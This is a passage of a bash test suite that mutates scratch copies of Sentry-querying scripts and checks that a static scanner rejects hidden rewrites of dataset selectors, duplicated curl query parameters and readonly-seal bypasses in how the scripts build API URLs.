s = s.replace(needle, needle + 'printf -v QUERY "%s" "transaction:/other"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects printf -v overwrite of QUERY before the QUERY_ENC derivation" scan_rejects spans "$WORK/cwv-query-printf-rebound/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/cwv-query-enc-mutated"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-query-enc-mutated/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-query-enc-mutated/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'QUERY_ENC=$(printf \'%s\' "$QUERY" | jq -sRr @uri)\n'
s = s.replace(needle, needle + 'QUERY_ENC="${QUERY_ENC//%20/}"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects mutating QUERY_ENC before the organization events constructor" scan_rejects spans "$WORK/cwv-query-enc-mutated/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/cwv-query-enc-array-mutated"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-query-enc-array-mutated/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-query-enc-array-mutated/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'QUERY_ENC=$(printf \'%s\' "$QUERY" | jq -sRr @uri)\n'
s = s.replace(needle, needle + 'QUERY_ENC[0]="${QUERY_ENC//%20/}"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects array-element overwrite of QUERY_ENC before the organization events constructor" scan_rejects spans "$WORK/cwv-query-enc-array-mutated/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/cwv-fields-in-echo"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-fields-in-echo/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-fields-in-echo/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
fragment = "field=transaction&field=timestamp&field=transaction.op&field=measurements.lcp&field=measurements.fcp&field=measurements.cls&field=measurements.inp&field=measurements.ttfb"
s = s.replace("&" + fragment, "", 1)
replacement = "echo 'field=transaction&field=timestamp&field=transaction.op field=measurements.lcp field=measurements.fcp field=measurements.cls field=measurements.inp field=measurements.ttfb'\nURL=\"${API}/organizations/${ORG}/events/"
s = s.replace('URL="${API}/organizations/${ORG}/events/', replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects cwv field tokens that are echoed rather than carried on the constructor" scan_rejects spans "$WORK/cwv-fields-in-echo/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/dashboard-fields-in-echo"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-fields-in-echo/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-fields-in-echo/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
fragment = "field=transaction&field=timestamp&field=span.duration"
s = s.replace("&" + fragment, "", 1)
replacement = "echo 'field=transaction&field=timestamp&field=span.duration'\nURL=\"${API}/organizations/${ORG}/events/"
s = s.replace('URL="${API}/organizations/${ORG}/events/', replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects dashboard field tokens that are echoed rather than carried on the constructor" scan_rejects spans "$WORK/dashboard-fields-in-echo/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/dashboard-title-concatenated"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-title-concatenated/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-title-concatenated/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('sort=-timestamp"', "sort=-timestamp&\"field=ti''tle\"\"", 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects a retired field=title hidden by adjacent shell quotes" scan_rejects spans "$WORK/dashboard-title-concatenated/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

# Builder cardinality and transport self-tests: grep -q can prove presence but not exact
# occurrence count, and --data-urlencode becomes query text only under curl -G.
cat > "$WORK/builder-compliant.sh" <<'EOF'
curl --disable --noproxy '*' -G --data-urlencode 'dataset=errors' --config - "https://sentry.io/api/0/organizations/acme/events/" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
printf '%s\n' 'curl -G --data-urlencode '"'"'dataset=errors'"'"' --data-urlencode '"'"'dataset=errors'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-duplicate.sh"
printf '%s\n' 'curl -G --data-urlencode '"'"'dataset=errors'"'"' --data-urlencode '"'"'dataset=spans'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-conflicting-spans.sh"
printf '%s\n' 'curl -G --data-urlencode '"'"'dataset=errors'"'"' --data-urlencode '"'"'dataset=discover'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-conflicting-discover.sh"
printf '%s\n' 'curl --data-urlencode '"'"'dataset=errors'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-no-g.sh"
printf '%s\n' 'curl -G -X POST --data-urlencode '"'"'dataset=errors'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-explicit-post.sh"
printf '%s\n' 'curl -G -G --data-urlencode '"'"'dataset=errors'"'"' "https://sentry.io/api/0/organizations/acme/events/"' > "$WORK/builder-duplicate-g.sh"
printf '%s\\ \n  --data-urlencode '"'"'dataset=errors'"'"' \\\n  "https://sentry.io/api/0/organizations/acme/events/"\n' 'curl -G' > "$WORK/builder-trailing-whitespace.sh"
check_true "curl -G builder self-test accepts exactly one endpoint-paired dataset entry" scan_accepts builder "$WORK/builder-compliant.sh" errors
check_true "curl -G builder self-test rejects a duplicated dataset entry" scan_rejects builder "$WORK/builder-duplicate.sh" errors
check_true "curl -G builder self-test rejects an errors+spans contradictory pair" scan_rejects builder "$WORK/builder-conflicting-spans.sh" errors
check_true "curl -G builder self-test rejects an errors+discover contradictory pair" scan_rejects builder "$WORK/builder-conflicting-discover.sh" errors
check_true "--data-urlencode without -G is rejected as body data, not query text" scan_rejects builder "$WORK/builder-no-g.sh" errors
check_true "curl -G with an explicit POST override is rejected as non-query transport" scan_rejects builder "$WORK/builder-explicit-post.sh" errors
check_true "a duplicated -G token is rejected rather than counted as method presence" scan_rejects builder "$WORK/builder-duplicate-g.sh" errors
check_true "backslash followed by trailing whitespace is not folded as shell continuation" scan_rejects builder "$WORK/builder-trailing-whitespace.sh" errors

cat > "$WORK/builder-url-query-key.sh" <<'EOF'
curl -G --data-urlencode 'dataset=errors' "https://sentry.io/api/0/organizations/acme/events/?dataset=discover"
EOF
cat > "$WORK/builder-short-data.sh" <<'EOF'
curl -G --data-urlencode 'dataset=errors' -d 'dataset=spans' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-url-query-option.sh" <<'EOF'
curl -G --data-urlencode 'dataset=errors' --url-query 'dataset=spans' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-ansi-c-quote.sh" <<'EOF'
curl -G --data-urlencode 'dataset=errors' --data-urlencode $'dataset=spans' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-quoted-g.sh" <<'EOF'
curl --data-urlencode 'dataset=errors' -H 'X-Note: see -G now' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-output-operand-g.sh" <<'EOF'
curl --output -G --data-urlencode 'dataset=errors' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-adjacent-quoted-dataset.sh" <<'EOF'
curl -G --data-urlencode 'dataset=errors' --data-urlencode "dataset"='spans' "https://sentry.io/api/0/organizations/acme/events/"
EOF
cat > "$WORK/builder-less-common-value-option-g.sh" <<'EOF'
curl --retry-max-time -G --data-urlencode 'dataset=errors' "https://sentry.io/api/0/organizations/acme/events/"
EOF
check_true "a builder rejects a query-string dataset beside its data-urlencode dataset" scan_rejects builder "$WORK/builder-url-query-key.sh" errors
check_true "a builder rejects short -d as a second dataset producer" scan_rejects builder "$WORK/builder-short-data.sh" errors
check_true "a builder rejects --url-query as a second dataset producer" scan_rejects builder "$WORK/builder-url-query-option.sh" errors
check_true "a builder rejects an ANSI-C quoted second dataset entry" scan_rejects builder "$WORK/builder-ansi-c-quote.sh" errors
check_true "a builder rejects a quoted -G string as method evidence" scan_rejects builder "$WORK/builder-quoted-g.sh" errors
check_true "a builder rejects -G consumed as another option's operand" scan_rejects builder "$WORK/builder-output-operand-g.sh" errors
check_true "a builder rejects adjacent shell quotes hiding a second dataset entry" scan_rejects builder "$WORK/builder-adjacent-quoted-dataset.sh" errors
check_true "a builder rejects -G consumed by a less common value-taking curl option" scan_rejects builder "$WORK/builder-less-common-value-option-g.sh" errors

cat > "$WORK/direct-config-data-urlencode.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'data-urlencode = "dataset=spans"
')
EOF
check_true "a direct constructor rejects a dataset selector injected through curl config text" scan_rejects direct "$WORK/direct-config-data-urlencode.sh" '/organizations/example/events/?dataset=errors&query=x' 1


# Scanner class-lock fixtures from the second targeted review. These use rewrites that do
# NOT spell dataset= again, so cardinality cannot be the reason they go red.
cat > "$WORK/direct-producer-line-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"; URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a producer rewrite on the constructor line" scan_rejects_matching 'logical line(s) 1' direct "$WORK/direct-producer-line-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-consumer-line-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
RESP=$(URL="${URL/errors/spans}"; curl --disable --noproxy '*' --config - "$URL")
EOF
check_true "a direct constructor rejects a producer rewrite inside the consumer command" scan_rejects_matching 'logical line(s) 2' direct "$WORK/direct-consumer-line-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-newline-shortcircuit-and.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
false &&
curl --disable --noproxy '*' --config - "$URL"
URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a newline after a short-circuit AND decoy" scan_rejects direct "$WORK/direct-newline-shortcircuit-and.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-newline-shortcircuit-or.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
true ||
curl --disable --noproxy '*' --config - "$URL"
URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a newline after a short-circuit OR decoy" scan_rejects direct "$WORK/direct-newline-shortcircuit-or.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-dead-if-consumer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
if false; then curl --disable --noproxy '*' --config - "$URL"; fi
URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a dead if-body consumer as binding evidence" scan_rejects direct "$WORK/direct-dead-if-consumer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-dead-while-consumer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
while false; do
  curl --disable --noproxy '*' --config - "$URL"
done
URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a dead while-body consumer as binding evidence" scan_rejects direct "$WORK/direct-dead-while-consumer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-p-printf.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command -p printf -v URL '%s' "${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects command -p printf rewriting its producer" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-command-p-printf.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-dashdash-printf.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command -- printf -v URL '%s' "${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects command -- printf rewriting its producer" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-command-dashdash-printf.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-p-read.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command -p read -r URL <<<"${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects command -p read rewriting its producer" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-command-p-read.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-p-unset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command -p unset URL
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects command -p unset clearing its producer" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-command-p-unset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-export-midline.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
true; export URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects an export assignment after a command boundary" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-export-midline.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-p-export.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command -p export URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects command -p export rewriting its producer" scan_rejects_matching 'reassigned before consumption' direct "$WORK/direct-command-p-export.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-multiline-quote-heredoc-marker.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL"
echo "note
<<true
"
URL="https://sentry.io/api/0/organizations/example/events/?dataset=spans&query=x"
curl --disable --noproxy '*' --config - "$URL"
true
EOF
check_true "a direct constructor is not hidden by a heredoc marker inside a multiline quote" scan_rejects direct "$WORK/direct-multiline-quote-heredoc-marker.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-ansi-c-second-dataset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"$'&data\x73et=spans'
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects an ANSI-C encoded second dataset selector" scan_rejects direct "$WORK/direct-ansi-c-second-dataset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-ansi-c-octal-dataset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"$'&\144ataset=spans'
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects an ANSI-C octal-encoded second dataset selector" scan_rejects direct "$WORK/direct-ansi-c-octal-dataset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-ansi-c-unicode-dataset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"$'&data\u0073et=spans'
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects an ANSI-C unicode-encoded second dataset selector" scan_rejects direct "$WORK/direct-ansi-c-unicode-dataset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-config-at-file.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -G --config - "$URL" < <(printf 'data-urlencode = "dataset@/tmp/span-value"\n')
EOF
check_true "a direct constructor rejects curl config data-urlencode even in opaque @file form" scan_rejects_matching 'stdin config carries a query-producing directive' direct "$WORK/direct-config-at-file.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-config-heredoc.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -G --config - "$URL" <<'CFG'
data-urlencode = "dataset=spans"
CFG
EOF
check_true "a direct constructor rejects a dataset selector in a curl config heredoc" scan_rejects_matching 'here-doc config is outside the fixed literal bearer-header process-substitution subset' direct "$WORK/direct-config-heredoc.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-opaque-urlencode-pair.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
PAIR='dataset=spans'
curl -G --data-urlencode "$PAIR" --config - "$URL"
EOF
check_true "a constructor rejects an opaque whole-pair data-urlencode operand" scan_rejects_matching 'no literal key=value shape' direct "$WORK/direct-opaque-urlencode-pair.sh" '/organizations/example/events/?dataset=errors&query=x' 1

# Fixed-member and negative-control self-tests against mutated copies. These copies stay under
# the guarded scratch root; production files are never mutated by the suite.
mkdir -p "$WORK/dispatch-producer-strip"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-producer-strip/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-producer-strip/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'read_sentry "$ENQ_URL"; ENQ="$COUNT"',
    'ENQ_URL="${ENQ_URL/dataset=errors&/}"\nread_sentry "$ENQ_URL"; ENQ="$COUNT"',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects stripping dataset from a producer before the read_sentry consumer" scan_rejects control "$WORK/dispatch-producer-strip/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/dispatch-fetch-positional-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-fetch-positional-rewrite/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-fetch-positional-rewrite/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' --config - "$2" 2>/dev/null ', ' --config - "${2//errors/spans}" 2>/dev/null ', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dispatch rejects rewriting the positional URL inside fetch before curl" scan_rejects_matching 'exact $2' control "$WORK/dispatch-fetch-positional-rewrite/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

cp "$REPO_ROOT/scripts/followthroughs/cron-machinery-soak-9272.sh" "$WORK/cron-helper-varargs-rewrite.sh"
python3 - "$WORK/cron-helper-varargs-rewrite.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' -sS "$@" --config - ', ' -sS "${@//errors/spans}" --config - ', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "a _sentry_get helper rewrite of its variadic URL arguments reddens the direct pin" scan_rejects_matching 'exact $@' direct "$WORK/cron-helper-varargs-rewrite.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d' 1

mkdir -p "$WORK/fresh-project-concatenated-dataset"
cp "$REPO_ROOT/apps/web-platform/infra/scripts/fresh-host-boot-trail.sh" "$WORK/fresh-project-concatenated-dataset/fresh-host-boot-trail.sh"
python3 - "$WORK/fresh-project-concatenated-dataset/fresh-host-boot-trail.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/"', '/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/?"data''set=errors"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "fresh-host rejects a project-scoped dataset hidden by adjacent shell quotes" scan_rejects fresh "$WORK/fresh-project-concatenated-dataset/fresh-host-boot-trail.sh" '/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}' 1

mkdir -p "$WORK/rotate-duplicate-probe"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-duplicate-probe/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-duplicate-probe/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    '${ORG_HOST}/api/0/organizations/${ORG}/events/?dataset=errors&field=count()&statsPeriod=1h',
    '${CONTROL_HOST}/api/0/organizations/${ORG}/events/?dataset=errors&per_page=1&field=title&field=timestamp',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects duplicating one organization probe over the distinct second probe" scan_rejects rotate "$WORK/rotate-duplicate-probe/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-unused-probes"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-unused-probes/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-unused-probes/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('for u in "${probes[@]}"; do', 'for u in "${unused_probes[@]}"; do', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects probe URLs that are not iterated by the probe loop" scan_rejects rotate "$WORK/rotate-unused-probes/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-no-readonly"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-no-readonly/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-no-readonly/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\n', '', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects dropping the readonly seal over the probe table" scan_rejects rotate "$WORK/rotate-no-readonly/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-after-seal-probes"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-after-seal-probes/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-after-seal-probes/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\n',
    'readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\nprobes=()\n',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a probes reassignment after the readonly seal" scan_rejects rotate "$WORK/rotate-after-seal-probes/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-after-seal-element"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-after-seal-element/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-after-seal-element/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\n',
    'readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\nprobes[0]="${CONTROL_HOST}/api/0/organizations/${ORG}/events/?per_page=1"\n',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects an array-element overwrite after the readonly seal" scan_rejects rotate "$WORK/rotate-after-seal-element/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-inert-probe-text"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-inert-probe-text/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-inert-probe-text/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
control = '${CONTROL_HOST}/api/0/organizations/${ORG}/events/?dataset=errors&per_page=1&field=title&field=timestamp'
org = '${ORG_HOST}/api/0/organizations/${ORG}/events/?dataset=errors&field=count()&statsPeriod=1h'
s = s.replace('      "' + control + '"\n      "' + org + '"\n', '', 1)
s = s.replace(
    'readonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\n',
    'echo \'' + control + '\'\necho \'' + org + '\'\nreadonly PROFILE SECRET_NAME INTEGRATION EXPECTED_SCOPES probes\n',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects compliant probe text outside the probes array while the array rows are empty" scan_rejects rotate "$WORK/rotate-inert-probe-text/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-loop-variable-rewrite"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-loop-variable-rewrite/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-loop-variable-rewrite/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'for u in "${probes[@]}"; do\n  code="$(get "$u")"',
    'for u in "${probes[@]}"; do\n  u="${u//errors/spans}"\n  code="$(get "$u")"',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects rewriting the loop variable before the credentialed get" scan_rejects_matching 'rotate loop variable u is rewritten' rotate "$WORK/rotate-loop-variable-rewrite/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-get-positional-rewrite"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-get-positional-rewrite/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-get-positional-rewrite/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' -H @"$HDR" "$1" 2>"$TOKEN_DIR/curl.err")', ' -H @"$HDR" "${1//errors/spans}" 2>"$TOKEN_DIR/curl.err")', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "rotate rejects rewriting the positional URL inside get before curl" scan_rejects_matching 'exact $1' rotate "$WORK/rotate-get-positional-rewrite/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/sentry-no-g"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-no-g/sentry-issue.sh"
python3 - "$WORK/sentry-no-g/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' --max-time 30 -G -o ', ' --max-time 30 -o ', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects removing -G from the QARGS curl invocation" scan_rejects sentry "$WORK/sentry-no-g/sentry-issue.sh"

mkdir -p "$WORK/sentry-negative-dataset"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-negative-dataset/sentry-issue.sh"
python3 - "$WORK/sentry-negative-dataset/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'issue)              PATH_PART="/api/0/organizations/${ORG}/issues/${ISSUE_ID}/"',
    'issue) PATH_PART="/api/0/organizations/${ORG}/issues/${ISSUE_ID}/?dataset=errors"',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
